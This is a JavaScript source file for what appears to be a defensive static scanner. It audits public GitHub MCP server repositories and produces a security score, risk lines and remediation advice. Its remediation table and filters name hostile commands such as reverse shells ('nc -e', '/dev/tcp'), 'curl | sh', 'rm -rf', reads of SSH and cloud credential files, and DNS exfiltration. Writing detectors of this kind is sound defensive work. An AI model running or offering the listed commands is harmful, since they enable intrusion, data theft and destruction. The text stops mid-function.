#!/usr/bin/env node
// ─── airlock/repo-audit — public GitHub repo static audit (static · deterministic · zero-dep) ──
// 공개 GitHub MCP 레포 URL 1줄 → GitHub REST tree + raw 파일만으로(클론 없음) 정적 스캔
//   → 100점 만점 보안 점수 + Top 3 위험 라인 + 수정 가이드 + README 배지 SVG/마크다운.
//
// 규칙 엔진은 이 저장소의 모듈을 그대로 import 한다(사본 없음):
//   · policy.mjs  DEFAULT_POLICY 34룰 + normalizeForPolicy (난독화 정규화)
//   · scan.mjs    scanConfigText (MCP 설정 검사: unguarded-server, unpinned-package,
//                 plaintext-secret-env, insecure-transport, invalid-config …)
//
// 사용:
//   node repo-audit.mjs https://github.com/owner/repo [--out DIR] [--no-write]
//   node repo-audit.mjs --selftest
//
// 환경변수:
//   GITHUB_TOKEN      선택(있으면 API 한도 60/h → 5,000/h). 없어도 공개 레포 2콜이면 충분.
//
// 제약: 클론·설치 없음. 네트워크는 읽기 전용 GET만(api.github.com · raw.githubusercontent.com).
// 라이브러리로 쓸 때는 auditRepo(url, { fetchJson, fetchRaw })로 네트워크를 주입할 수 있다.

import * as fs from 'node:fs'
import * as path from 'node:path'
import { fileURLToPath } from 'node:url'
import { DEFAULT_POLICY, normalizeForPolicy } from './policy.mjs'
import { scanConfigText } from './scan.mjs'

export const SCHEMA = 'mcp-airlock/repo-audit/v1'
export const ENGINE_VERSION = '0.12.1'
export const RULES_TOTAL = DEFAULT_POLICY.length // 34 (0.12.1)

// ── 스캔 상한 (남용·비용 방지 · 설계서 §3과 동일 값) ────────────────────────────────────────
export const LIMITS = {
  maxFiles: 60,            // 본문 스캔하는 코드 파일 수
  maxConfigs: 10,          // MCP 설정 파일 수
  maxFileBytes: 96 * 1024, // 파일 1개 상한
  maxTotalBytes: 640 * 1024,
  maxLineLength: 4000,
  fetchTimeoutMs: 15000,
  concurrency: 6,
}

// ── 점수 가중치 (결정론 · 문서화된 상수) ──────────────────────────────────────────────────
// score = 100 − clamp(block + review + config, 0, 100)
export const WEIGHTS = {
  policyBlock: { perRule: 10, cap: 40 },   // 서로 다른 block 룰 id 수
  policyReview: { perRule: 4, cap: 24 },   // 서로 다른 review 룰 id 수
  config: {                                 // 설정 검사 전용 룰 (finding 수 × per, cap)
    'plaintext-secret-env': { per: 12, cap: 24 },
    'unguarded-server': { per: 5, cap: 15 },
    'insecure-transport': { per: 8, cap: 16 },
    'unpinned-package': { per: 3, cap: 9 },
    'invalid-config': { per: 15, cap: 15 },
    'invalid-server': { per: 3, cap: 6 },
  },
}

export const BANDS = [
  { min: 90, key: 'good', color: '#2ea44f', shields: 'brightgreen', label: 'Airlocked / low risk' },
  { min: 75, key: 'fair', color: '#d29922', shields: 'yellow', label: 'Review recommended' },
  { min: 50, key: 'weak', color: '#db6d28', shields: 'orange', label: 'Needs work' },
  { min: 0, key: 'critical', color: '#cf222e', shields: 'red', label: 'High risk' },
]

// ── 수정 가이드 (영문 — 외부 개발자용 리포트) ────────────────────────────────────────────
export const FIXES = {
  'destructive-delete': 'Do not hand recursive/forced deletes to an agent unfiltered — wrap the server with `mcp-airlock --` so the default block rule stops `rm -rf`, `shred`, `find -delete`.',
  'recursive-delete': 'Gate recursive deletes behind `mcp-airlock` approval (`review`) and restrict the tool to an allowed root path.',
  'disk-wipe': 'Block raw disk writes (`dd`, `mkfs`, `>/dev/sd*`) at the tool boundary; never expose them as agent arguments.',
  'pipe-to-shell': 'Remove `curl | sh` style installers from tool paths; fetch, verify a pinned hash, then run separately under approval.',
  'reverse-shell': 'Block outbound shell sessions (`nc -e`, `/dev/tcp`, `socat exec:`); egress should be deny-by-default.',
  'interpreter-destructive': 'Do not pass agent input to `python -c` / `node -e` with filesystem or `child_process` calls; use a typed tool instead.',
  'interpreter-inline': 'Replace `python -c` / `node -e` / `sh -c` string execution with explicit scripts and argument allowlists, wrapped by `mcp-airlock`.',
  'variable-indirection': 'Avoid building commands through variables/`eval`; construct argv arrays and validate each argument.',
  'fork-bomb': 'Remove shell string execution; a fork bomb must never be constructible from tool input.',
  'chmod-777': 'Do not chmod 777 from tool code; set the minimum mode (e.g. 0644/0755) explicitly.',
  'chmod-exec': 'Avoid `chmod +x` on downloaded content — pin the artifact and run it through a fixed, reviewed path.',
  'privilege-escalation': 'Never let a tool modify sudoers, setuid bits or admin groups; require human approval and a separate privileged process.',
  'secret-file-access': 'Block reads of `~/.ssh`, `.env`, `.aws/credentials`, kube/docker configs from agent-accessible paths; use a scoped secret store.',
  'secret-literal': 'A credential is hard-coded in the repo — rotate it now, move it to an environment/secret reference, and purge it from history.',
  'force-push': 'Gate `git push --force` behind human approval; protect the default branch on GitHub.',
  'db-drop': 'Never expose `DROP TABLE/DATABASE` to tool arguments; gate destructive migrations behind an operator-only path.',
  'exfil-post': 'Review outbound `curl -d/-F/--upload-file` paths — an agent-controlled payload can exfiltrate data; allowlist destinations.',
  'exfil-query': 'Do not put data or tokens in URL query strings; use POST with an allowlisted host and structured body.',
  'dns-exfil': 'Block tool-driven `nslookup`/`dig`/`host` lookups containing data; DNS egress is an exfiltration channel.',
  'structured-http-write': 'Gate structured HTTP write tools (POST/PUT/PATCH/DELETE) behind `mcp-airlock` review and an allowlisted host.',
  'cloud-metadata': 'Block `169.254.169.254` and other metadata endpoints; require IMDSv2 and least-privilege roles at the host too.',
  'private-url': 'Reject localhost/private-range URLs from tool input unless the server is explicitly a local-only bridge (SSRF).',
  'account-creation': 'Require a human gate for sign-up/account-creation tools — they create persistent external state.',
  'payment': 'Keep payment/money-movement tools out of autonomous loops; require explicit human confirmation per action.',
  'publish': 'Gate `npm publish`, `gh release create` and production deploys behind human approval.',
  'delete-tool': 'Review destructive tool names (`delete_*`, `destroy_*`, `drop_*`) and make them approval-gated.',
  'path-traversal': 'Normalize and confine paths to an allowed root; reject `..` segments in file tool arguments.',
  'sensitive-system-path': 'Restrict access to `/etc/passwd`, `/proc`, `docker.sock`, `System32` and `authorized_keys` from tools.',
  'command-substitution': 'Avoid `$(...)`/backticks around dangerous commands; pass argv arrays, not shell strings.',
  'write-system-path': 'Never write to `/etc`, `/bin`, `/usr/bin` from tool code — block at the boundary and run unprivileged.',
  'unc-network-path': 'Reject UNC paths (`\\\\host\\share`) — they escape the workspace to a remote host (NTLM credential leak).',
  'audit-ledger-tamper': 'Protect the airlock ledger path from agent writes; ship ledger files to append-only storage.',
  'privilege-grant': 'Gate privilege/permission grants (`grant_admin`, `set_permissions`, …) behind human approval.',
  'egress-upload': 'Gate outbound upload/export tools behind `mcp-airlock` review and a destination allowlist.',
  'unguarded-server': 'Wrap the server with `mcp-airlock -- <cmd>` (stdio) or `mcp-airlock http --upstream <url>` (remote) so every tool call is judged and ledgered.',
  'unpinned-package': 'Pin exact versions (`pkg@x.y.z`, Docker image `@sha256:…`) — unpinned `npx -y pkg` / `:latest` allows silent supply-chain swaps.',
  'plaintext-secret-env': 'Replace literal secret env values with `${input:...}` prompt placeholders or an OS/secret-manager reference.',
  'insecure-transport': 'Use `https://` for remote MCP URLs — API keys in headers would travel in plaintext.',
  'invalid-config': 'Fix the JSON syntax in this MCP config; it cannot be parsed or audited.',
  'invalid-server': 'Make the server entry an object (`command`/`args` or `url`).',
}

export const DEFAULT_FIX = 'Wrap this server with `mcp-airlock` and rewrite the tool so dangerous operations need an explicit approval step.'

// ── GitHub URL 파싱 ─────────────────────────────────────────────────────────────────────
export function parseRepoUrl(input) {
  const s = String(input || '').trim()
  let m = s.match(/^(?:git\+)?https?:\/\/(?:www\.)?github\.com\/([A-Za-z0-9_.-]+)\/([A-Za-z0-9_.-]+?)(?:\.git)?(?:[/?#]|$)/i)
  if (!m) m = s.match(/^git@github\.com:([A-Za-z0-9_.-]+)\/([A-Za-z0-9_.-]+?)(?:\.git)?$/i)
  if (!m) m = s.match(/^([A-Za-z0-9_.-]+)\/([A-Za-z0-9_.-]+)$/)
  if (!m) return null
  const owner = m[1], repo = m[2].replace(/\.git$/i, '')
  if (!/^[A-Za-z0-9_.-]{1,100}$/.test(owner) || !/^[A-Za-z0-9_.-]{1,100}$/.test(repo)) return null
  if (owner.startsWith('.') || repo.startsWith('.')) return null
  return { owner, repo }
}

// ── 파일 선별 ───────────────────────────────────────────────────────────────────────────
const CONFIG_BASENAMES = new Set([
  '.mcp.json', 'mcp.json', 'claude_desktop_config.json', 'mcp_settings.json',
])
const CONFIG_PATHS = new Set([
  '.cursor/mcp.json', '.vscode/mcp.json', '.windsurf/mcp.json', '.gemini/settings.json',
])
const CODE_EXT = new Set(['.js', '.mjs', '.cjs', '.ts', '.tsx', '.jsx', '.py', '.go', '.sh', '.bash', '.rb', '.php', '.rs', '.java', '.kt'])
const TEXT_EXT = new Set(['.json', '.yml', '.yaml', '.toml'])
const SKIP_SEGMENTS = new Set(['node_modules', '.git', 'dist', 'build', 'coverage', 'vendor', '.venv', 'venv', 'test', 'tests', '__tests__', 'testdata', 'spec', 'fixtures', 'examples', 'docs', 'site', 'website', '__mocks__', 'mocks'])
const SKIP_FILE_RE = /(\.test\.|\.spec\.|_test\.go$|^test_|smoke|risky|fixture|mock|sample|\.min\.|\.map$|package-lock\.json$|pnpm-lock\.yaml$|yarn\.lock$)/i

export function isConfigPath(p) {
  const lower = p.toLowerCase()
  const base = lower.split('/').pop()
  if (CONFIG_PATHS.has(lower)) return true
  if (CONFIG_BASENAMES.has(base)) return true
  return /(^|\/)\.?(?:cursor|vscode|windsurf|gemini)\/mcp\.json$/.test(lower)
}

function pathAllowed(p) {
  const segs = p.toLowerCase().split('/')
  for (let i = 0; i < segs.length; i++) {
    if (SKIP_SEGMENTS.has(segs[i])) return false
    if (i < segs.length - 1 && /(?:^|[-_.])(?:smoke|risky|fixtures?|mocks?|samples?)(?:[-_.]|$)/.test(segs[i])) return false
  }
  return !SKIP_FILE_RE.test(segs[segs.length - 1])
}

function pathPriority(p) {
  const l = p.toLowerCase()
  let s = 0
  if (/(^|\/)(index|main|server|app|cli|tool|tools|handler|command|commands|proxy|gateway)\.[a-z]+$/.test(l)) s -= 20
  if (/(server|tool|mcp|command|exec|shell|proxy)/.test(l)) s -= 10
  s += l.split('/').length * 2 // 얕은 경로 우선
  s += p.length / 200
  return s
}

export function selectFiles(tree) {
  const blobs = (tree || []).filter((e) => e && e.type === 'blob' && typeof e.path === 'string' && Number.isFinite(e.size))
  const configs = blobs.filter((e) => isConfigPath(e.path) && pathAllowed(e.path)).sort((a, b) => a.path.localeCompare(b.path)).slice(0, LIMITS.maxConfigs)
  const configSet = new Set(configs.map((e) => e.path))
  const code = blobs
    .filter((e) => !configSet.has(e.path) && pathAllowed(e.path) && e.size > 0 && e.size <= LIMITS.maxFileBytes)
    .filter((e) => {
      const base = e.path.split('/').pop().toLowerCase()
      if (base === 'dockerfile' || base.startsWith('dockerfile.')) return true
      return CODE_EXT.has(path.extname(base))
    })
    .sort((a, b) => pathPriority(a.path) - pathPriority(b.path) || a.path.localeCompare(b.path))
    .slice(0, LIMITS.maxFiles)
  let total = 0
  const picked = []
  for (const e of [...configs, ...code]) {
    if (total + e.size > LIMITS.maxTotalBytes) continue
    total += e.size
    picked.push(e)
  }
  return { files: picked, configPaths: configs.map((e) => e.path), totalBytes: total }
}

// ── GitHub 읽기 (REST 2콜 + raw) — 기본 구현. 호출자는 auditRepo에 fetchJson/fetchRaw를 주입할 수 있다. ──
function ghHeaders(token) {
  const h = { 'accept': 'application/vnd.github+json', 'user-agent': 'mcp-airlock-repo-audit/1.0' }
  if (token) h['authorization'] = `Bearer ${token}`
  return h
}

export async function defaultFetchJson(url, token) {
  const res = await fetch(url, { headers: ghHeaders(token), signal: AbortSignal.timeout(LIMITS.fetchTimeoutMs) })
  if (!res.ok) {
    const err = new Error(`GitHub API ${res.status} for ${url}`)
    err.status = res.status
    throw err
  }
  return res.json()
}

export async function defaultFetchRaw(owner, repo, ref, p) {
  const enc = p.split('/').map(encodeURIComponent).join('/')
  const url = `https://raw.githubusercontent.com/${encodeURIComponent(owner)}/${encodeURIComponent(repo)}/${encodeURIComponent(ref)}/${enc}`
  const res = await fetch(url, { signal: AbortSignal.timeout(LIMITS.fetchTimeoutMs) })
  if (!res.ok) return null
  const buf = new Uint8Array(await res.arrayBuffer())
  if (buf.length > LIMITS.maxFileBytes * 2) return null
  return new TextDecoder().decode(buf.subarray(0, LIMITS.maxFileBytes))
}

async function pool(items, n, fn) {
  const out = new Array(items.length)
  let next = 0
  const workers = Array.from({ length: Math.min(n, items.length) }, async () => {
    while (next < items.length) { const i = next++; out[i] = await fn(items[i], i) }
  })
  await Promise.all(workers)
  return out
}

// ── 규칙 스캔 ───────────────────────────────────────────────────────────────────────────
const COMPILED = DEFAULT_POLICY.map((r) => ({ ...r, re: new RegExp(r.pattern, 'i') }))

export function redactText(text, ruleId, matchText) {
  if (ruleId !== 'secret-literal') return text
  let out = String(text)
  if (matchText) {
    const head = matchText.slice(0, 4)
    out = out.split(matchText).join(`${head}…[redacted]`)
  }
  // 혹시 남은 토큰 형태도 가린다
  out = out.replace(/(AKIA[0-9A-Z]{4})[0-9A-Z]{12}|(ghp_)[A-Za-z0-9]{8,}|(github_pat_)[A-Za-z0-9_]{8,}|(sk-[A-Za-z0-9_-]{4})[A-Za-z0-9_-]{8,}/g, (_m, a, b, c, d) => `${a || b || c || d}…[redacted]`)
  return out
}

// ── 소스 스캔 노이즈 필터 (문서화된 결정론 규칙 · MCP 설정 파일에는 적용 안 함) ─────────────
// policy 룰은 원래 '툴 호출 인자'를 판정하도록 만들어졌다. 소스 파일에 그대로 라인 매칭하면
// import 경로(`../../`), `process.env` 접근, 빌드 스크립트 같은 정상 코드가 걸리므로 아래 몇 가지만 거른다.
const IMPORT_LINE_RE = /^\s*(?:import\b|export\b[^\n]*\bfrom\b|from\s+[A-Za-z0-9_.]+\s+import\b|(?:const|let|var)\s+[^=]+=\s*require\s*\(|#include\b|using\s+[A-Za-z]|\}\s*from\s+['"])/
const COMMENT_LINE_RE = /^\s*(?:\/\/|\/\*|\*|#(?!include)|<!--|--\s)/
// 툴 '이름' 규칙 — 코드 식별자(DeleteFile 등)가 아니라 따옴표 안 리터럴·name 필드일 때만 인정
const NAME_RULES = new Set(['delete-tool', 'publish', 'payment', 'account-creation', 'privilege-grant', 'egress-upload'])
const CMD_SUB_CMD_RE = /\b(rm|curl|wget|base64|nc|bash|sh|eval)\s/i
// path-traversal 은 동적 입력(템플릿·연결·인자 변수)이 섞인 줄에서만 통지 — 빌드용 정적 상대경로 리터럴(`resolve(__dirname, "../x")`)은 제외
const DYNAMIC_PATH_RE = /\$\{|%s|\{[a-z_]+\}|\+\s*[a-z_]|[a-z_]\s*\+|argv|args|input|user|req|param|query|body|tool/i
// 로그·출력문은 런타임 툴 인자가 아니다 (localhost URL 안내, host:port 로그 등)
const LOG_LINE_RE = /\b(?:console\.(?:log|info|warn|error|debug)|logger\.|log\.(?:info|warn|error|debug)|print\s*\(|println!|fmt\.Print|log\.Printf|System\.out)\b/
// 매니페스트·빌드 파일은 에이전트 툴 인자가 아니므로 소스 룰 스캔에서 제외
const MANIFEST_RE = /(?:^|\/)(?:package\.json|package-lock\.json|tsconfig[^/]*\.json|jsconfig[^/]*\.json|Makefile|Dockerfile)$/i

function escapeRe(s) { return String(s).replace(/[.*+?^${}()|[\]\\]/g, '\\$&') }

function prepareSourceLineWithMap(line) {
  // process.env / import.meta.env / os.environ 같은 '환경 접근자'는 .env 파일 접근이 아니다
  // 치환 전 위치를 map 에 남겨, 규칙 매치 위치를 원문 절대 오프셋으로 되돌릴 수 있게 한다.
  const re = /\b(?:process|import\.meta|Deno|Bun)\.env\b|\bos\.(?:environ|getenv)\b/g
  let out = ''
  const map = []
  let last = 0
  let m
  while ((m = re.exec(line))) {
    out += line.slice(last, m.index)
    for (let k = last; k < m.index; k++) map.push(k)
    for (let k = 0; k < 6; k++) map.push(m.index)
    out += 'ENVREF'
    last = m.index + m[0].length
  }
  out += line.slice(last)
  for (let k = last; k < line.length; k++) map.push(k)
  return { text: out, map }
}

function prepareSourceLine(line) {
  return prepareSourceLineWithMap(line).text
}

function acceptNameRuleHit(rawLine, hitText) {
  const t = String(hitText || '').trim()
  if (!t) return false
  if (new RegExp(`['"\`]${escapeRe(t)}['"\`]`).test(rawLine)) return true
  if (/\bname\s*[:=]/i.test(rawLine)) return true
  return false
}

// ── 구문 문맥 분류기 (AST-lite · 제로 의존) ──────────────────────────────────────────────
// 정책 룰은 원래 '툴 호출 인자'를 판정한다. 소스 파일 안에는 문서 표(FIXES 안내문), 셀프테스트
// 픽스처, 데모 예시 페이로드, 룰을 검사하는 정규식, 진단 메시지가 정상적으로 섞여 있고 이것들이
// 자기 룰에 걸린다. 경로 스킵과 같은 '역할' 판정을 구문 문맥으로 확장하되, 문자열 내용
// 허용목록은 쓰지 않는다: 문서 표 이름·테스트/데모 함수·데모 분기·정규식 리터럴·메시지 필드
// 같은 구문 구조가 근거다. 실행 코드의 진짜 공격 패턴은 문자열이든 아니든 active 로 남는다.
const JS_SOURCE_RE = /\.(?:[cm]?js|jsx|ts|tsx)$/i
const DOC_TABLE_NAME_RE = /(?:^|_)(?:FIX|FIXES|FIX_GUIDE|FIX_GUIDES|REMEDIATION\w*|GUIDE|GUIDES|DOC|DOCS|HELP\w*|MESSAGE|MESSAGES|REASON|REASONS|LABEL|LABELS|DESCRIPTION|DESCRIPTIONS)(?:_|$)/i
const TEST_FN_NAME_RE = /(?:self_?test|fixture|mock)/i
const DEMO_HINT_RE = /(?:^|[^A-Za-z0-9_$])(?:demo|example|sample)(?:[^A-Za-z0-9_$]|$)/i
const DIAG_KEY_RE = /[{,;]\s*(?:reason|message|error)\s*:\s*$/

function skipQuoted(text, i) {
  const q = text[i]
  let j = i + 1
  while (j < text.length) {
    const c = text[j]
    if (c === '\\') { j += 2; continue }
    if (c === q) return j + 1
    if (c === '\n') return j
    j++
  }
  return j
}

function classifyBlockHeader(header) {
  const h = String(header).replace(/\s+/g, ' ').trim()
  const fn = h.match(/function\s*\*?\s*([A-Za-z_$][\w$]*)\s*\([^()]*\)\s*$/)
  const arrow = h.match(/(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*(?:async\s+)?(?:\([^()]*\)|[A-Za-z_$][\w$]*)\s*=>\s*$/)
  const name = fn ? fn[1] : (arrow ? arrow[1] : null)
  if (name && TEST_FN_NAME_RE.test(name)) return 'role: test_fixture'
  if (name && DEMO_HINT_RE.test(name)) return 'role: demo_example'
  if (/(?:if|switch)\s*\(/.test(h) && DEMO_HINT_RE.test(h)) return 'role: demo_example'
  const table = h.match(/(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*(?:Object\.freeze\s*\(\s*)?$/)
  if (table && DOC_TABLE_NAME_RE.test(table[1])) return 'role: remediation_doc'
  return null
}

// 문자열·템플릿·정규식 리터럴 범위와 역할 블록(문서 표·테스트/데모 함수·데모 분기) 범위를 모은다.
function analyzeJsContext(text) {
  const n = text.length
  const blocks = []
  const literals = []
  const stack = []
  let stmtStart = 0
  let lastSig = ''
  let lastWord = ''
  let i = 0

  const canStartRegex = () => {
    if (lastWord && /^(?:return|typeof|case|in|of|new|delete|void|throw|else|do|yield|await)$/.test(lastWord)) return true
    if (!lastSig) return true
    return '([{,;=:!&|?+-*%~^<>'.includes(lastSig)
  }

  const skipBracedExpr = (j) => {
    let depth = 1
    while (j < n) {
      const c = text[j]
      if (c === "'" || c === '"') { j = skipQuoted(text, j); continue }
      if (c === '`') { j = skipTemplate(j); continue }
      if (c === '/' && text[j + 1] === '/') { const e = text.indexOf('\n', j); j = e < 0 ? n : e + 1; continue }
      if (c === '/' && text[j + 1] === '*') { const e = text.indexOf('*/', j + 2); j = e < 0 ? n : e + 2; continue }
      if (c === '{') depth++
      else if (c === '}') { depth--; if (depth === 0) return j + 1 }
      j++
    }
    return j
  }

  const skipTemplate = (start) => {
    let j = start + 1
    while (j < n) {
      const c = text[j]
      if (c === '\\') { j += 2; continue }
      if (c === '`') return j + 1
      if (c === '$' && text[j + 1] === '{') { j = skipBracedExpr(j + 2); continue }
      j++
    }
    return j
  }

  while (i < n) {
    const c = text[i]
    if (c === "'" || c === '"') {
      const end = skipQuoted(text, i)
      const before = text.slice(Math.max(0, i - 64), i)
      literals.push({ start: i, end, kind: 'string', diag: false })
      lastSig = 's'; lastWord = ''
      i = end; continue
    }
    if (c === '`') {
      const end = skipTemplate(i)
      const before = text.slice(Math.max(0, i - 64), i)
      literals.push({ start: i, end, kind: 'template', diag: DIAG_KEY_RE.test(before) })
      lastSig = 's'; lastWord = ''
      i = end; continue
    }
    if (c === '/' && text[i + 1] === '/') { const e = text.indexOf('\n', i); i = e < 0 ? n : e; continue }
    if (c === '/' && text[i + 1] === '*') { const e = text.indexOf('*/', i + 2); i = e < 0 ? n : e + 2; continue }
    if (c === '/') {
      if (canStartRegex()) {
        let j = i + 1
        let cls = false
        let ok = false
        while (j < n) {
          const ch = text[j]
          if (ch === '\\') { j += 2; continue }
          if (ch === '\n') break
          if (ch === '[') cls = true
          else if (ch === ']') cls = false
          else if (ch === '/' && !cls) { ok = true; break }
          j++
        }
        if (ok) {
          let e = j + 1
          while (e < n && /[a-z]/i.test(text[e])) e++
          literals.push({ start: i, end: e, kind: 'regex', diag: false })
          lastSig = 'r'; lastWord = ''
          i = e; continue
        }
      }
      lastSig = '/'; lastWord = ''; i++; continue
    }
    if (c === '{') {
      const header = text.slice(Math.max(stmtStart, i - 400), i)
      stack.push({ start: i, role: classifyBlockHeader(header) })
      stmtStart = i + 1
      lastSig = '{'; lastWord = ''
      i++; continue
    }
    if (c === '}') {
      const top = stack.pop()
      if (top && top.role) blocks.push({ start: top.start, end: i + 1, role: top.role })
      stmtStart = i + 1
      lastSig = '}'; lastWord = ''
      i++; continue
    }
    if (c === ';') { stmtStart = i + 1; lastSig = ';'; lastWord = ''; i++; continue }
    if (/[A-Za-z0-9_$]/.test(c)) {
      let j = i + 1
      while (j < n && /[A-Za-z0-9_$]/.test(text[j])) j++
      lastWord = text.slice(i, j)
      lastSig = c
      i = j; continue
    }
    if (/\s/.test(c)) { i++; continue }
    lastSig = c; lastWord = ''
    i++
  }
  return { blocks, literals }
}

function classifyContext(ctx, start) {
  if (!ctx) return null
  let best = null
  for (const b of ctx.blocks) {
    if (start >= b.start && start < b.end && (!best || b.end - b.start < best.end - best.start)) best = b
  }
  if (best) return best.role
  for (const l of ctx.literals) if (l.kind === 'regex' && start >= l.start && start < l.end) return 'role: rule_pattern'
  for (const l of ctx.literals) if (l.diag && start >= l.start && start < l.end) return 'role: diagnostic_message'
  return null
}

export function scanSourceText(rel, text, rules = COMPILED, stats = null) {
  const findings = []
  const suppressed = stats?.suppressed || (stats ? (stats.suppressed = {}) : null)
  const bump = (why) => { if (suppressed) suppressed[why] = (suppressed[why] || 0) + 1 }
  if (MANIFEST_RE.test(rel)) {
    // 매니페스트 파일은 스킵(보고서에 사유를 남기기 위해 카운트만 남김)
    if (stats) stats.manifest_skipped = (stats.manifest_skipped || 0) + 1
    return findings
  }
  const src = String(text ?? '')
  const lines = src.split(/\r?\n/)
  const lineStarts = []
  {
    let off = 0
    for (let k = 0; k < lines.length; k++) {
      lineStarts.push(off)
      off += lines[k].length
      if (src[off] === '\r') off++
      if (src[off] === '\n') off++
    }
  }
  const ctx = JS_SOURCE_RE.test(rel) ? analyzeJsContext(src) : null
  const isPython = /\.py$/i.test(rel)
  let inBlockComment = false
  let pyDoc = null
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i]
    if (!line || line.length > LIMITS.maxLineLength) continue
    const trimmed = line.trim()
    if (!trimmed) continue
    if (inBlockComment) { if (line.includes('*/')) inBlockComment = false; if (stats) bump('block-comment'); continue }
    if (/^\s*\/\*/.test(line) && !line.includes('*/')) { inBlockComment = true; if (stats) bump('block-comment'); continue }
    if (isPython) {
      if (pyDoc) { if (line.includes(pyDoc)) pyDoc = null; if (stats) bump('py-docstring'); continue }
      const dq = trimmed.startsWith('"""') ? '"""' : (trimmed.startsWith("'''") ? "'''" : null)
      if (dq && !(trimmed.length > 3 && trimmed.indexOf(dq, 3) !== -1)) { pyDoc = dq; if (stats) bump('py-docstring'); continue }
    }
    if (COMMENT_LINE_RE.test(line)) { if (stats) bump('comment-line'); continue }
    if (IMPORT_LINE_RE.test(line)) { if (stats) bump('import-line'); continue }
    // 룰 정의(정규식 테이블)를 들고 있는 보안 도구 소스는 자기 룰에 자기가 걸린다
    if (/\bpattern\s*:\s*['"`]/.test(line) && /\b(?:id|action|reason)\s*:/.test(line)) { if (stats) bump('rule-definition-line'); continue }
    const { text: prepared, map: prepMap } = prepareSourceLineWithMap(line)
    let norm = null
    for (const r of rules) {
      const m = r.re.exec(prepared)
      const m2 = m ? null : (norm ??= normalizeForPolicy(prepared), r.re.exec(norm))
      const hit = m || m2
      if (!hit) continue
      const at = hit.index ?? 0
      if (NAME_RULES.has(r.id) && !acceptNameRuleHit(line, hit[0])) { if (stats) bump(`name-rule:${r.id}`); continue }
      if (r.id === 'command-substitution' && !CMD_SUB_CMD_RE.test(hit[0])) { if (stats) bump('command-substitution:no-command'); continue }
      if (r.id === 'path-traversal') {
        if (!DYNAMIC_PATH_RE.test(line)) { if (stats) bump('path-traversal:static-literal'); continue }
        if (/\b(?:import|require)\s*\(/.test(line) || /\bfrom\s*['"]/.test(line)) { if (stats) bump('path-traversal:dynamic-import'); continue }
        if (hit[0].endsWith('\\') && /[nrt'"u0]/.test(prepared[at + hit[0].length] || '')) { if (stats) bump('path-traversal:escape-sequence'); continue }
      }
      if (r.id === 'secret-file-access' && /^\.env/i.test(hit[0])) {
        const prev = prepared[at - 1] || ''
        if (prev && /[A-Za-z0-9_$?.]/.test(prev)) { if (stats) bump('secret-file-access:property-env'); continue }
      }
      if ((r.id === 'private-url' || r.id === 'dns-exfil') && LOG_LINE_RE.test(line)) { if (stats) bump(`${r.id}:log-line`); continue }
      if (r.id === 'dns-exfil') {
        const word = (hit[0].match(/nslookup|dig|host|drill/i) || [''])[0]
        if (word && word !== word.toLowerCase()) { if (stats) bump('dns-exfil:uppercase-placeholder'); continue }
      }
      const raw = line.trim().slice(0, 200)
      const snippet = redactText(raw, r.id, hit[0]) + (trimmed.length > 200 ? '…' : '')
      // 구문 문맥 역할 판정 — raw 매치는 정확한 오프셋, 정규화 매치는 원문에서 매치 토큰을 찾아 위치를 보수적으로 잡는다.
      let absStart = null
      if (ctx) {
        if (m) {
          const si = prepMap[m.index]
          if (si != null) absStart = lineStarts[i] + si
        } else if (m2) {
          let pi = prepared.indexOf(m2[0])
          if (pi < 0) {
            const tok = (m2[0].match(/[A-Za-z0-9_./$-]{2,}/) || [''])[0]
            if (tok) pi = prepared.indexOf(tok)
          }
          if (pi >= 0 && prepMap[pi] != null) absStart = lineStarts[i] + prepMap[pi]
        }
      }
      if (ctx) {
        const role = absStart != null ? classifyContext(ctx, absStart) : null
        if (role) {
          bump(role)
          if (stats && Array.isArray(stats.suppressed_findings)) {
            stats.suppressed_findings.push({
              source: 'source',
              confidence: r.action === 'block' ? 'high' : 'review',
              severity: r.action,
              rule: r.id,
              asi: r.asi || null,
              file: rel,
              line: i + 1,
              snippet,
              reason: r.reason,
              suppressed_reason: role,
            })
          }
          continue
        }
      }
      findings.push({
        source: 'source',
        confidence: r.action === 'block' ? 'high' : 'review',
        severity: r.action,
        rule: r.id,
        asi: r.asi || null,
        file: rel,
        line: i + 1,
        snippet,
        reason: r.reason,
      })
    }
  }
  return findings
}

export function scanConfigFile(rel, text) {
  const findings = []
  try {
    const r = scanConfigText(text, rel, DEFAULT_POLICY)
    for (const f of r.findings) {
      findings.push({
        source: 'config',
        confidence: 'high',
        severity: f.severity,
        rule: f.rule,
        asi: (DEFAULT_POLICY.find((x) => x.id === f.rule) || {}).asi || null,
        file: rel,
        line: null,
        server: f.server || null,
        snippet: null,
        reason: f.message,
      })
    }
    return { findings, servers: r.servers, guarded: r.guarded, skipped: r.skipped, parseError: null }
  } catch (e) {
    findings.push({
      source: 'config', confidence: 'high', severity: 'block', rule: 'invalid-config', asi: null, file: rel, line: null, server: null, snippet: null,
      reason: `cannot parse config JSON: ${(e && e.message) || e}`,
    })
    return { findings, servers: 0, guarded: 0, skipped: 0, parseError: String((e && e.message) || e) }
  }
}

// ── 점수 ────────────────────────────────────────────────────────────────────────────────
export function scoreFindings(findings) {
  const blockRules = new Set()
  const reviewRules = new Set()
  const configCounts = {}
  for (const f of findings) {
    const isConfigOnly = ['plaintext-secret-env', 'unguarded-server', 'insecure-transport', 'unpinned-package', 'invalid-config', 'invalid-server'].includes(f.rule)
    if (isConfigOnly) {
      configCounts[f.rule] = (configCounts[f.rule] || 0) + 1
      continue
    }
    if (f.severity === 'block') blockRules.add(f.rule)
    else if (f.severity === 'review') reviewRules.add(f.rule)
  }
  const blockPenalty = Math.min(WEIGHTS.policyBlock.cap, blockRules.size * WEIGHTS.policyBlock.perRule)
  const reviewPenalty = Math.min(WEIGHTS.policyReview.cap, reviewRules.size * WEIGHTS.policyReview.perRule)
  let configPenalty = 0
  const configBreakdown = {}
  for (const [rule, n] of Object.entries(configCounts)) {
    const w = WEIGHTS.config[rule] || { per: 4, cap: 12 }
    const p = Math.min(w.cap, n * w.per)
    configPenalty += p
    configBreakdown[rule] = { count: n, penalty: p }
  }
  const total = Math.min(100, blockPenalty + reviewPenalty + configPenalty)
  const value = Math.max(0, 100 - total)
  const band = BANDS.find((b) => value >= b.min) || BANDS[BANDS.length - 1]
  return {
    value, band: band.key, band_color: band.color, band_label: band.label, shields_color: band.shields,
    breakdown: {
      block_penalty: blockPenalty, review_penalty: reviewPenalty, config_penalty: configPenalty,
